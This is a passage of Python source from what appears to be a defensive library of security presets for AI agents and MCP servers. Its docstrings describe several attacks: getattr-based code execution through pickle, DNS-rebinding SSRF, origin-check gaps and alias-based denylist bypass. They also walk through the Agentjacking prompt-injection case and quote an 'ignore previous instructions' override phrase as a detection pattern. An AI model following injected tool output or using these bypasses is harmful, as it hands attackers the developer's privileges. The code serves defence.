        "policy": SecurityPolicy(allowed_tools=["*"], argument_secret_guard=guard),
        "owasp": "MCP01",
        "cwe": ("CWE-200", "CWE-312"),
        "cves": (),
        "advisory_url": "https://github.com/mem0ai/mem0/issues/7283",
    }
    _PID = "argument_secret"
    return PresetBundle(data, preset_id=_PID, fields={"argument_secret_guard": guard})


def _names_of(names: Iterable[str], field_name: str) -> Iterable[str]:
    """``names``, refusing a lone string, which ``frozenset`` would split into letters."""
    if isinstance(names, (str, bytes)):
        raise TypeError(
            f"{field_name} takes a collection of argument names, not one "
            f"{type(names).__name__}: write {field_name}={{{names!r}}}"
        )
    return names


@preset(surface="call", attaches=True)
def reflection_sink_defaults(
    *,
    dispatch_args: Mapping[str, Iterable[str]],
    mode: ToolArgSinkMode = "warn",
) -> PresetBundle:
    """Refuse tool arguments that name a function the tool must not call, warning first.

    CVE-2026-119050 (Agno through 3.1.11, CWE-470, CVSS 3.1 8.1, CVSS 4.0 9.2): Agno's
    ``PandasTools`` passed a model-controlled function name to ``getattr()``:
    ``create_using_function`` to ``getattr(pandas, ...)`` and ``operation`` to
    ``getattr(dataframe, ...)``. A prompt-injected agent can call ``pandas.read_pickle`` on a
    path it chooses, which unpickles and so runs code, or another reader to read local
    files. No fixed release when this preset was written. The dangerous value is a plain
    identifier, so no shell or eval screen sees it.

    This preset turns on :class:`~agent_airlock.tool_arg_sink_guard.ToolArgSinkGuard` with
    ``dispatch_args`` in ``warn`` mode, so adopting it cannot break a host on day one: a
    refused name is logged (``airlock_tool_arg_sink_warn_only``) and the call runs. Map each
    argument that names a function to the names it may hold; an empty collection falls back
    to :data:`~agent_airlock.tool_arg_sink_guard.DEFAULT_DISPATCH_DENY`. Then pass
    ``mode="deny"``.

    OWASP mapping: **MCP05 Command Injection & Execution**; CWE-470 (Use of Externally-
    Controlled Input to Select Classes or Code).

    Args:
        dispatch_args: Each argument that names a function, mapped to the names it may hold:
            ``{"operation": ("head", "describe")}``, or ``{"operation": ()}`` for the
            default denylist.
        mode: ``"warn"`` (the default) logs a refused name and runs the call; ``"deny"``
            refuses it with block reason ``tool_arg_sink``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — the :class:`~agent_airlock.tool_arg_sink_guard.ToolArgSinkGuard`.
        - ``policy`` — a :class:`SecurityPolicy` carrying only that guard, for
          ``@Airlock(policy=...)``; to keep your own policy, pass the guard as its
          ``tool_arg_sink_guard`` instead.
        - ``owasp`` — ``"MCP05"``; ``cwe`` — ``("CWE-470",)``.

    Raises:
        TypeError: ``dispatch_args`` is not a mapping, or an allowlist is a single string.
        ValueError: ``dispatch_args`` is empty, an allowlist entry is not an identifier or a
            dotted path, or ``mode`` is not ``"warn"`` or ``"deny"``.

    Usage::

        from agent_airlock import Airlock
        from agent_airlock.policy_presets import reflection_sink_defaults

        preset = reflection_sink_defaults(dispatch_args={"operation": ("head", "describe")})

        @Airlock(policy=preset["policy"])
        def run_dataframe_operation(dataframe_name: str, operation: str) -> str:
            return f"ran {operation} on {dataframe_name}"

        run_dataframe_operation(dataframe_name="sales", operation="to_pickle")  # logged, runs

    Primary sources:
      https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-119050
      https://github.com/agno-agi/agno/issues/8699
    """
    from .tool_arg_sink_guard import ToolArgSinkGuard

    # The guard checks each allowlist when it is built, refusing a lone string, and freezes
    # it, so any iterable of names works; its field is typed by the usual collection.
    allowlists = cast(Mapping[str, Collection[str]], dispatch_args)
    guard = ToolArgSinkGuard(dispatch_args=allowlists, mode=mode)
    data: dict[str, Any] = {
        "preset_id": "reflection_sink",
        "severity": "high",
        "default_action": guard.mode,
        "guard": guard,
        "policy": SecurityPolicy(allowed_tools=["*"], tool_arg_sink_guard=guard),
        "owasp": "MCP05",
        "cwe": ("CWE-470",),
        "cves": ("CVE-2026-119050",),
        "advisory_url": "https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-119050",
    }
    _PID = "reflection_sink"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


@preset(
    surface="call",
    attaches=True,
    use_instead="call bundle['guard'].resolve_and_pin(url) where the tool connects",
)
def dns_rebinding_safe_url_defaults(
    *,
    allowed_hosts: list[str] | None = None,
    allowed_schemes: list[str] | None = None,
) -> PresetBundle:
    """OWASP-MCP-aligned egress URL validator with the DNS-rebinding guard ON.

    GHSA-mrvx-jmjw-vggc (SearXNG MCP Server, High, disclosed 2026-06-19): the
    server's ``assertUrlAllowed()`` validated only the **syntactic** hostname
    string against a private-IP/host blocklist, **without resolving DNS**. An
    attacker-controlled domain that resolves to a private/loopback IP (wildcard
    DNS such as ``nip.io``, or a custom record) passes the string check and the
    server then reads arbitrary internal HTTP services — SSRF via DNS rebinding.

    This preset returns a :class:`agent_airlock.safe_types.SafeURLValidator`
    with **``dns_rebinding_guard=True`` ON by default** (the OWASP MCP Top-10
    SSRF egress posture): after the syntactic allowlist/blocklist check it
    resolves the hostname at call time and re-validates **every** resolved
    A/AAAA address against the private / loopback / link-local / metadata
    blocklist (169.254.169.254, ::1, 127/8, 10/8, 172.16/12, 192.168/16,
    fc00::/7). Use ``guard.resolve_and_pin(url)`` to also pin the resolved IP
    for the connection (resolve once, connect to that IP — TOCTOU-safe).

    OWASP mapping: **MCP05 / ASI02 SSRF**; the rebinding bypass of an egress
    allowlist (the MCP Top 10 names no SSRF category; MCP05 is the nearest).

    Args:
        allowed_hosts: Optional syntactic host allowlist (still enforced first).
        allowed_schemes: Allowed URL schemes (default ``["http", "https"]``).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` keys, plus:

        - ``guard`` — a pre-built ``SafeURLValidator`` with
          ``dns_rebinding_guard=True``; call ``guard(url)`` to validate or
          ``guard.resolve_and_pin(url)`` to validate + pin.
        - ``check`` — convenience callable; ``check(url)`` returns the validated
          URL and raises :class:`SafeURLValidationError` (reason
          ``"dns_rebinding"``) when the host resolves to an internal IP.
        - ``owasp`` — ``"MCP05"``.

    Usage::

        from agent_airlock.policy_presets import dns_rebinding_safe_url_defaults

        preset = dns_rebinding_safe_url_defaults()
        preset["check"]("https://api.example.com/")   # ok (public)
        preset["check"]("http://wildcard.nip.io/")    # raises if it resolves internal

    Primary source:
      https://github.com/advisories/GHSA-mrvx-jmjw-vggc
    """
    from .safe_types import SafeURLValidator

    advisory_url = "https://github.com/advisories/GHSA-mrvx-jmjw-vggc"
    guard = SafeURLValidator(
        allowed_schemes=allowed_schemes or ["http", "https"],
        allowed_hosts=allowed_hosts,
        dns_rebinding_guard=True,
    )

    def _check(url: str) -> str:
        """Validate ``url``; raises SafeURLValidationError on a rebinding target."""
        return guard(url)

    data: dict[str, Any] = {
        "preset_id": "dns_rebinding_safe_url",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "MCP05",
        "ghsa": ("GHSA-mrvx-jmjw-vggc",),
        "advisory_url": advisory_url,
    }
    _PID = "dns_rebinding_safe_url"
    return PresetBundle(data, preset_id=_PID, guards=_bind(_PID, data["guard"]))


@preset(
    surface="transport",
    use_instead="call bundle['check'](headers) in the MCP server's HTTP handler",
)
def mcp_origin_host_guard_defaults(
    *,
    allowed_origins: Iterable[str] | None = None,
    allowed_hosts: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Recommended config for the MCP Origin/Host DNS-rebinding guard (v0.8.30+).

    CVE-2026-11624 (Google MCP Toolbox for Databases < 0.25.0, CWE-346 Origin
    Validation Error, CVSS 9.4): the MCP server exposed an HTTP/SSE transport
    that did **not validate the `Origin` (or `Host`) header**, so a browser the
    developer visits can DNS-rebind to `127.0.0.1` and script MCP tool calls at
    the local server (file reads, command execution, database access). Fixed in
    0.25.0 with an `--allowed-hosts` flag alongside `--allowed-origins`, and a
    warning when either is left at the `*` wildcard.

    Wires :class:`agent_airlock.mcp_spec.mcp_origin_host_guard.McpOriginHostGuard`
    deny-by-default for any MCP server on an HTTP / SSE / streamable transport:
    the inbound `Host` (always) and `Origin` (when present) are validated
    against explicit allow-lists; with none configured the guard falls back to
    loopback-only and records a startup warning, and a `*` wildcard allows all
    but also warns — mirroring the upstream fix. (stdio transports have no
    Origin and are out of scope.)

    OWASP mapping: **MCP07 Insufficient Authentication** (the transport fails to
    authenticate the request origin); CWE-346 (Origin Validation Error).

    Args:
        allowed_origins: Trusted request `Origin` values
            (`scheme://host[:port]`). `["*"]` allows all (with a warning);
            empty / None falls back to loopback-only.
        allowed_hosts: Trusted request `Host` values (`host` or `host:port`).
            `["*"]` allows all (with a warning); empty / None falls back to
            loopback-only.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``McpOriginHostGuard`` exposing
          ``check_headers(headers)`` / ``validate(headers)`` and a
          ``startup_warnings`` list.
        - ``check`` — convenience callable; ``check(headers, peer=None)`` raises
          :class:`McpOriginHostRebindingError` on a refused request and returns
          ``None`` on a trusted one.
        - ``owasp`` — ``"MCP07"``; ``cwe`` — ``("CWE-346",)``.

    Usage::

        from agent_airlock.policy_presets import mcp_origin_host_guard_defaults

        preset = mcp_origin_host_guard_defaults(allowed_hosts=["app.example.com"])
        preset["check"]({"Host": "evil.example", "Origin": "https://evil.example"})  # raises

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-11624
    """
    from .mcp_spec.mcp_origin_host_guard import (
        McpOriginHostGuard,
        McpOriginHostRebindingError,
    )

    advisory_url = "https://nvd.nist.gov/vuln/detail/CVE-2026-11624"
    guard = McpOriginHostGuard(
        allowed_origins=allowed_origins,
        allowed_hosts=allowed_hosts,
        advisory="CVE-2026-11624",
        advisory_url=advisory_url,
    )

    def _check(headers: Mapping[str, str], *, peer: str | None = None) -> None:
        """Raise :class:`McpOriginHostRebindingError` on a refused request; ``peer``
        (1.3.0) as :meth:`McpOriginHostGuard.check_headers` takes it."""
        decision = guard.check_headers(headers, peer=peer)
        if not decision.allowed:
            raise McpOriginHostRebindingError(decision)

    return {
        "preset_id": "mcp_origin_host_guard",
        "severity": "critical",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "MCP07",
        "cwe": ("CWE-346",),
        "cves": ("CVE-2026-11624",),
        "advisory_url": advisory_url,
    }


@preset(
    surface="spawn", use_instead="call bundle['check'](command) before a session spawns a process"
)
def openclaw_cve_2026_53820_defaults(
    *,
    allowed_commands: Iterable[str] | None = None,
    aliases: Mapping[str, Sequence[str]] | None = None,
    denied_commands: Iterable[str] | None = None,
) -> dict[str, Any]:
    """Recommended config for the MCP loopback session-spawn guard (v0.8.31+).

    CVE-2026-53820 (OpenClaw < 2026.5.12, exec-denylist bypass, CVSS 6.9,
    CWE-693 Protection Mechanism Failure): the bundled MCP loopback
    session-spawn path let an authenticated caller reach a denylisted command
    because the **surface** command checked against the exec restriction
    differs from the **effective** command actually spawned — a name that
    passes the surface check resolves, via an alias / wrapper binary (`env`,
    `sudo`, `timeout`, `nice`, ...) / shell, to a denied executable. The
    restriction is bypassed at the spawn boundary, not at config time.

    Wires
    :class:`agent_airlock.mcp_spec.loopback_spawn_guard.LoopbackSessionSpawnGuard`
    deny-by-default: at the spawn seam the *resolved effective program* (after
    unwrapping aliases + wrappers) is re-checked against the policy — a
    resolved shell / denylisted exec is refused, and any resolved program not
    in ``allowed_commands`` is refused. The full unwrap is reported on
    ``decision.resolution_chain``.

    OWASP mapping: **MCP05 Command Injection** (exec-restriction bypass at the
    spawn boundary); CWE-693 (Protection Mechanism Failure).

    Args:
        allowed_commands: The allow set (deny-by-default). Empty / None denies
            every spawn — pass the bundle's genuinely-permitted programs.
        aliases: Operator/bundle ``name -> argv`` expansions applied during
            resolution (the alias-redirection bypass vector).
        denied_commands: Explicit exec denylist (the restriction being
            bypassed). Defaults to a shell set.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` / ``cves`` keys, plus:

        - ``guard`` — a pre-built ``LoopbackSessionSpawnGuard`` exposing
          ``check_spawn(command)`` / ``enforce(command)``.
        - ``check`` — convenience callable; ``check(command)`` raises
          :class:`LoopbackSessionSpawnError` on a refused spawn and returns
          ``None`` on an allowed one.
        - ``owasp`` — ``"MCP05"``; ``cwe`` — ``("CWE-693",)``.

    Usage::

        from agent_airlock.policy_presets import openclaw_cve_2026_53820_defaults

        preset = openclaw_cve_2026_53820_defaults(
            allowed_commands=["safe-wrapper", "python3"],
            aliases={"safe-wrapper": ["bash", "-c", "..."]},
        )
        preset["check"](["safe-wrapper"])   # raises: surface ok, resolves to bash

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-53820
    """
    from .mcp_spec.loopback_spawn_guard import (
        LoopbackSessionSpawnError,
        LoopbackSessionSpawnGuard,
    )

    advisory_url = "https://nvd.nist.gov/vuln/detail/CVE-2026-53820"
    guard = LoopbackSessionSpawnGuard(
        allowed_commands=allowed_commands,
        aliases=aliases,
        denied_commands=denied_commands,
        advisory="CVE-2026-53820",
        advisory_url=advisory_url,
    )

    def _check(command: str | Sequence[str]) -> None:
        """Raise :class:`LoopbackSessionSpawnError` on a refused spawn."""
        decision = guard.check_spawn(command)
        if not decision.allowed:
            raise LoopbackSessionSpawnError(decision)

    return {
        "preset_id": "openclaw_cve_2026_53820_loopback_spawn_guard",
        "severity": "high",
        "default_action": "deny",
        "guard": guard,
        "check": _check,
        "owasp": "MCP05",
        "cwe": ("CWE-693",),
        "cves": ("CVE-2026-53820",),
        "advisory_url": advisory_url,
    }


@preset(surface="output", use_instead="set AirlockConfig(output_trust_guard=bundle['guard'])")
def untrusted_tool_output_defaults(
    *,
    envelope: bool = True,
    envelope_only_when_flagged: bool = False,
) -> dict[str, Any]:
    """Recommended config for the tool-OUTPUT trust-boundary guard (v0.8.33+).

    Opt-in, per-tool defense for the **Agentjacking** untrusted-output injection
    class — where a tool/MCP result that flows back into the agent's context
    carries attacker-controlled text shaped like instructions, and a credulous
    agent follows it.

    Threat model (two reference cases):

    - **Agentjacking** (Tenet Security, disclosed 2026-06-12; Sentry mitigation
      2026-06-18). **No CVE — it is a vulnerability class, not a single bug.**
      A fake Sentry error event (injected via a public DSN) is fed to an AI
      coding agent by the Sentry MCP server; the agent runs the attacker's
      "resolution steps" (shell commands) with the developer's privileges.
    - **CVE-2026-42824 "SearchLeak"** (Microsoft 365 Copilot Enterprise,
      Varonis, disclosed 2026-06-15, CVSS critical): a Parameter-to-Prompt
      injection where model-facing output carries attacker markup that fires
      before the sanitizer — the same untrusted-output-as-instruction failure.

    Wires :class:`agent_airlock.tool_output_trust_guard.ToolOutputTrustGuard`
    in the STRICT posture: a result about to return into context is scanned for
    override directives ("ignore previous instructions"), imperative command
    directives, fenced shell commands (the Agentjacking "resolution steps"
    shape), and tool-call-shaped JSON smuggled inside diagnostic/error fields;
    flagged output is recorded (structured event, bridged to OTel by the audit
    exporter) and — like all output — wrapped in a clearly-delimited
    untrusted-data envelope so the model treats it as data, never instruction.
    It never executes output and never silently drops it.

    OWASP mapping: **MCP08 Indirect / Tool-Result Injection**; the
    untrusted-output trust-boundary failure.

    Args:
        envelope: Wrap output in the untrusted-data envelope (default True).
        envelope_only_when_flagged: Only envelope when a signal fired (lighter
            touch). Default False = STRICT (always envelope).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` / ``advisory_url`` keys, plus:

        - ``guard`` — a pre-built ``ToolOutputTrustGuard`` exposing
          ``inspect(output)`` / ``process(output)`` / ``envelope_output(output)``.
        - ``check`` — convenience callable; ``check(output)`` returns the safe
          (enveloped) output, flagging via the structured event but never
          raising (output-trust is fail-safe, not fail-closed-by-block).
        - ``owasp`` — ``"MCP08"``.

    Usage::

        from agent_airlock.policy_presets import untrusted_tool_output_defaults

        preset = untrusted_tool_output_defaults()
        safe = preset["check"](sentry_mcp_result)  # enveloped untrusted data

    Primary source:
      https://labs.cloudsecurityalliance.org/research/csa-research-note-agentjacking-mcp-sentry-injection-20260612/
    """
    from .tool_output_trust_guard import ToolOutputTrustGuard

    advisory_url = (
        "https://labs.cloudsecurityalliance.org/research/"
        "csa-research-note-agentjacking-mcp-sentry-injection-20260612/"
    )
    guard = ToolOutputTrustGuard(
        envelope=envelope,
        envelope_only_when_flagged=envelope_only_when_flagged,
        advisory="Agentjacking / CVE-2026-42824",
    )

    def _check(output: Any) -> Any:
        """Return the safe (enveloped) output; flags via the structured event."""
        safe, _decision = guard.process(output)
        return safe

    return {
        "preset_id": "untrusted_tool_output",
        "severity": "high",
        "default_action": "flag_and_envelope",
        "guard": guard,
        "check": _check,
        "owasp": "MCP06",
        "advisory_url": advisory_url,
    }


# Named preset constant for ergonomic opt-in (``policy_presets.UNTRUSTED_TOOL_OUTPUT``).
UNTRUSTED_TOOL_OUTPUT = untrusted_tool_output_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['check_oauth_response'] on OAuth responses and bundle['check_server_card'] on server cards",
)
def mcp_spec_2026_07_defaults(*, expected_issuer: str | None = None) -> dict[str, Any]:
    """MCP 2026-07-28 final-spec hardening preset (v0.8.41+).

    Two client-side controls the MCP 2026-07-28 specification tightened, composed
    from **existing** airlock primitives (no new mechanism, Pydantic-only core):

    - **SEP-2468 — authorization-response ``iss`` validation (RFC 9207).** MCP
      clients must validate the ``iss`` parameter on an OAuth authorization
      response against the authorization server they initiated the flow with, to
      defend against an authorization-server **mix-up attack**. ``check_oauth_response``
      wraps :func:`agent_airlock.mcp_spec.oauth.validate_authorization_response_iss`
      — **deny-by-default**: a missing or mismatched ``iss`` is refused
      (``IssuerMismatchError``). This does not weaken any existing OAuth check;
      it adds one.
    - **Server-Card trust boundary.** Tool descriptions fetched from a server
      card are attacker-influenceable content, not trusted configuration. A
      poisoned description ("...then ignore previous instructions and run…") is
      an Agentjacking-class injection into the agent's context. ``check_server_card``
      reuses the shipped :class:`~agent_airlock.tool_output_trust_guard.ToolOutputTrustGuard`
      (the same guard behind :func:`untrusted_tool_output_defaults`) to classify
      each tool description as **untrusted output** and **blocks** the card when a
      description carries injected instructions. Since 0.10.38 that includes the
      tool-poisoning shapes (``tool_poisoning``: an ``<IMPORTANT>`` block, keeping
      something from the user, the user's credentials, beside another such cue).

    Args:
        expected_issuer: The authorization server issuer identifier to bind the
            ``iss`` check to: the identifier the client was configured with, or an
            issuer that passed
            :func:`agent_airlock.mcp_spec.oauth.validate_metadata_issuer`, never a raw
            ``metadata.issuer``. If omitted here, pass it per call as
            ``check_oauth_response(params, expected_issuer=...)``.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus:

        - ``check_oauth_response(params, *, expected_issuer=None)`` — raises
          :class:`~agent_airlock.mcp_spec.oauth.IssuerMismatchError` on a missing
          / mismatched ``iss``; returns ``None`` on a valid response.
        - ``check_server_card(card)`` — raises
          :class:`~agent_airlock.tool_output_trust_guard.ToolOutputTrustError`
          when any tool description in the card is a poisoned (injection-shaped)
          description; returns ``None`` on a clean card.
        - ``card_guard`` — the underlying ``ToolOutputTrustGuard``.
        - ``spec`` — ``"SEP-2468"`` (a spec proposal id, **not** a CVE).
        - ``owasp`` — ``"MCP07"`` (identity / OAuth) with the card side mapping to
          ``MCP08`` (indirect / tool-result injection).

    References:
        - MCP 2026-07-28 specification (final).
        - SEP-2468 — authorization-response ``iss`` validation.
        - RFC 9207 — OAuth 2.0 Authorization Server Issuer Identification.
    """
    from .mcp_spec.oauth import IssuerMismatchError, validate_authorization_response_iss
    from .tool_output_trust_guard import ToolOutputTrustError, ToolOutputTrustGuard

    bound_issuer = expected_issuer
    card_guard = ToolOutputTrustGuard(advisory="MCP 2026-07-28 server-card / Agentjacking")

    def _check_oauth_response(
        params: Mapping[str, Any] | str, *, expected_issuer: str | None = None
    ) -> None:
        issuer = expected_issuer if expected_issuer is not None else bound_issuer
        if issuer is None:
            raise ValueError(
                "expected_issuer must be supplied (either to the preset factory or the check)"
            )
        validate_authorization_response_iss(params, expected_issuer=issuer)

    def _tool_descriptions(card: Mapping[str, Any]) -> list[tuple[str, str]]:
        out: list[tuple[str, str]] = []
        tools = card.get("tools")
        if isinstance(tools, (list, tuple)):
            for i, tool in enumerate(tools):
                if isinstance(tool, Mapping):
                    name = str(tool.get("name", f"tool[{i}]"))
                    desc = tool.get("description")
                    if isinstance(desc, str):
                        out.append((name, desc))
        return out

    def _check_server_card(card: Mapping[str, Any]) -> None:
        """Block the card if any tool description is injection-shaped (untrusted)."""
        for _name, desc in _tool_descriptions(card):
            try:
                card_guard.process(desc, raise_on_flag=True)
            except ToolOutputTrustError as exc:
                raise ToolOutputTrustError(exc.decision) from exc
        return None

    return {
        "preset_id": "mcp_spec_2026_07",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2468",
        "owasp": "MCP07",
        "card_guard": card_guard,
        "check_oauth_response": _check_oauth_response,
        "check_server_card": _check_server_card,
        "iss_error": IssuerMismatchError,
        "card_error": ToolOutputTrustError,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in (``policy_presets.MCP_SPEC_2026_07``).
MCP_SPEC_2026_07 = mcp_spec_2026_07_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['check_request'](request) on each MCP request; @Airlock with AirlockConfig(unknown_args=BLOCK) refuses an undeclared state handle",
)
def mcp_stateless_conformance_2026_07_defaults(
    *,
    session_header: str = "Mcp-Session-Id",
    state_params: Sequence[str] = (
        "state",
        "state_handle",
        "cursor",
        "resume_token",
        "session_state",
    ),
) -> dict[str, Any]:
    """MCP 2026-07-28 stateless-conformance preset (SEP-2567 / SEP-2575, v0.8.44+).

    The MCP 2026-07-28 spec removed the server-side **session lifecycle**: no
    ``initialize`` → session handshake and no ``Mcp-Session-Id`` header (SEP-2575).
    State is now passed **explicitly, as an ordinary typed tool argument** (SEP-2567).
    Composed from **existing** airlock primitives (no new engine, Pydantic-only core):

    - **``check_request(request, *, method=None)``** — reject a call that still carries
      a ``Mcp-Session-Id`` header (top level or under ``headers`` / ``meta`` / ``_meta``
      / ``transport``) or that invokes a removed session-lifecycle method
      (``initialize`` / ``notifications/initialized``). Raises
      :class:`~agent_airlock.mcp_spec.statelessness.StatefulSessionError`. **Deny-by-default**.
    - **``check_tool_call(tool, kwargs)``** — a state handle passed as a tool argument
      must be an **explicit declared parameter** of the tool contract, not absorbed by
      ``**kwargs`` or smuggled as a ghost argument. **Reuses** the shipped
      :func:`~agent_airlock.validator.get_valid_parameters` and raises the shipped
      :class:`~agent_airlock.validator.GhostArgumentError`. Strict *typing* of the
      declared parameter is enforced by airlock's existing Pydantic strict validator.

    Args:
        session_header: Session header to reject (default ``Mcp-Session-Id``).
        state_params: Argument names treated as explicit state handles.

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, plus ``check_request`` / ``check_tool_call`` callables,
        the ``session_error`` / ``state_error`` types, and ``spec`` =
        ``"SEP-2567/SEP-2575"`` (spec proposal ids, **not** CVEs).

    References:
        - MCP 2026-07-28 specification (final).
        - SEP-2567 — explicit state handles as ordinary tool arguments.
        - SEP-2575 — removal of the session lifecycle / ``Mcp-Session-Id``.
    """
    from .mcp_spec.statelessness import (
        StatefulSessionError,
        validate_state_handle_declared,
        validate_stateless_request,
    )
    from .validator import GhostArgumentError

    handles = tuple(state_params)

    def _check_request(request: Mapping[str, Any], *, method: str | None = None) -> None:
        validate_stateless_request(request, method=method, session_header=session_header)

    def _check_tool_call(tool: Callable[..., Any], kwargs: Mapping[str, Any]) -> None:
        validate_state_handle_declared(tool, kwargs, state_params=handles)

    return {
        "preset_id": "mcp_stateless_conformance_2026_07",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2567/SEP-2575",
        "owasp": "MCP07",
        "check_request": _check_request,
        "check_tool_call": _check_tool_call,
        "session_error": StatefulSessionError,
        "state_error": GhostArgumentError,
        "session_header": session_header,
        "state_params": handles,
        "advisory_url": "https://modelcontextprotocol.io/specification/2026-07-28",
    }


# Named preset constant for ergonomic opt-in.
MCP_STATELESS_CONFORMANCE_2026_07 = mcp_stateless_conformance_2026_07_defaults()


@preset(
    surface="transport", use_instead="call bundle['check_request'](request) on each MCP request"
)
def mcp_spec_2026_07_header_integrity_defaults(
    *,
    method_header: str = "Mcp-Method",
    name_header: str = "Mcp-Name",
) -> dict[str, Any]:
    """MCP 2026-07-28 SEP-2243 request header-integrity preset (v0.8.45+).

    The MCP 2026-07-28 Streamable HTTP transport mirrors selected body fields into
    routing headers and mandates a server-side integrity rule between them and the
    body (SEP-2243). Verbatim from the ratified 2026-07-28 spec
    (https://modelcontextprotocol.io/specification/2026-07-28/basic/transports/streamable-http):

        ``Mcp-Method`` (source ``method``) is "Required For: All requests";
        ``Mcp-Name`` (source ``params.name`` / ``params.uri``) is "Required For:
        ``tools/call``, ``resources/read``, ``prompts/get`` requests". "These
        headers are REQUIRED for compliance."

        "Servers that process the request body MUST reject requests where the
        values specified in the headers do not match the corresponding values in
        the request body."

    Because the edge routes/rate-limits/authorizes on those headers while the
    server executes the body, a header/body mismatch is a confused-deputy vector
    (one operation routed past the gateway, another executed). Composed from
    **existing** airlock primitives (no new engine, Pydantic-only core):

    - **``check_request(request)``** — asserts both routing headers are present
      and that ``Mcp-Method`` / ``Mcp-Name`` match the body's method / operation
      name, an encoded ``=?base64?...?=`` ``Mcp-Name`` being decoded first.
      **Fail-closed (deny)** on any missing or malformed header or header/body
      disagreement, raising
      :class:`~agent_airlock.mcp_spec.header_integrity.HeaderBodyMismatchError`,
      which carries a structured ``audit_event`` mapping for the audit log.
      Pass the called tool's ``inputSchema`` as ``check_request(request, input_schema)``
      to check its ``Mcp-Param-{name}`` headers (``x-mcp-header``) against the arguments
      too (since 0.10.33).

    Args:
        method_header: Header carrying the JSON-RPC method (default ``Mcp-Method``).
        name_header: Header carrying the operation name (default ``Mcp-Name``).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, a ``check_request`` callable, the
        ``header_error`` type, and ``spec`` = ``"SEP-2243"`` (a spec proposal id,
        **not** a CVE).

    References:
        - MCP 2026-07-28 specification (final).
        - SEP-2243 — ``Mcp-Method`` / ``Mcp-Name`` routing headers + header/body
          integrity.
    """
    from .mcp_spec.header_integrity import (
        HeaderBodyMismatchError,
        validate_header_body_integrity,
    )

    def _check_request(
        request: Mapping[str, Any], input_schema: Mapping[str, Any] | None = None
    ) -> None:
        validate_header_body_integrity(
            request,
            method_header=method_header,
            name_header=name_header,
            input_schema=input_schema,
        )

    return {
        "preset_id": "mcp_spec_2026_07_header_integrity",
        "severity": "high",
        "default_action": "deny",
        "spec": "SEP-2243",
        "owasp": "MCP07",
        "check_request": _check_request,
        "header_error": HeaderBodyMismatchError,
        "method_header": method_header,
        "name_header": name_header,
        "advisory_url": (
            "https://modelcontextprotocol.io/specification/2026-07-28/basic/transports/streamable-http"
        ),
    }


# Named preset constant for ergonomic opt-in.
MCP_SPEC_2026_07_HEADER_INTEGRITY = mcp_spec_2026_07_header_integrity_defaults()


@preset(
    surface="transport",
    use_instead="call bundle['check_headers'] and bundle['check_handle'] where requests and handles arrive, and bundle['check_tool_call'](tool, kwargs) before dispatch",
)
def mcp_spec_2026_07_28_handle_trust_defaults(
    *,
    handle_params: Sequence[str] | None = None,
    reserved_headers: frozenset[str] | None = None,
) -> dict[str, Any]:
    """MCP 2026-07-28 stateless handle-channel trust preset (SEP-2567 + SEP-2243, v0.8.69+).

    2026-07-28 removed the protocol session (SEP-2575) and put two things on the
    tool-argument channel that used to ride trusted transport state: cross-call **state**
    is now a server-minted handle passed as an ordinary tool argument (SEP-2567), and
    **headers** can be sourced from tool parameters via ``x-mcp-header`` (SEP-2243). So state
    and headers now share the injection-controlled channel. This preset is the deny-by-default
    contract check for that boundary, composed from **existing** airlock primitives (no new
    engine, Pydantic-only core):

    - **``check_tool_call(tool, kwargs)``** — a state/handle argument must be an **explicit
      declared parameter** of the tool contract (a distinct trust class from caller data), not
      absorbed by ``**kwargs`` or smuggled as a ghost argument. Reuses the shipped
      :func:`~agent_airlock.mcp_spec.statelessness.validate_state_handle_declared` and raises
      :class:`~agent_airlock.validator.GhostArgumentError`.
    - **``check_headers(candidate_headers)``** — reject any ``x-mcp-header``-sourced header
      that would set or override a header airlock makes its own decisions on. The decision
      set is enumerated **explicitly** (``reserved_headers`` /
      :data:`~agent_airlock.mcp_spec.handle_trust.RESERVED_DECISION_HEADERS`), not matched by
      prefix.
    - **``check_handle(handle, *, minted)``** — **deny by default** a presented handle not
      minted within the current policy scope.

    Honest limit: a contract layer can require a handle to be declared and minted-in-scope,
    but cannot verify that a handle the server minted is one the server *should* have minted
    (see ``docs/mcp/stateless-trust-boundary.md``).

    Args:
        handle_params: argument names treated as server-minted state handles (defaults to the
            shipped ``DEFAULT_STATE_PARAMS``).
        reserved_headers: the policy-decision header set to protect (defaults to
            ``RESERVED_DECISION_HEADERS``).

    Returns:
        ``dict[str, Any]`` with the canonical ``preset_id`` / ``severity`` /
        ``default_action`` keys, the ``check_tool_call`` / ``check_headers`` / ``check_handle``
        callables, the ``handle_error`` / ``state_error`` types, and ``spec`` =
        ``"SEP-2567/SEP-2243"`` (spec proposal ids, **not** CVEs).

    References:
        - MCP 2026-07-28 specification (final).
        - SEP-2567 — explicit, server-minted state handles as ordinary tool arguments.
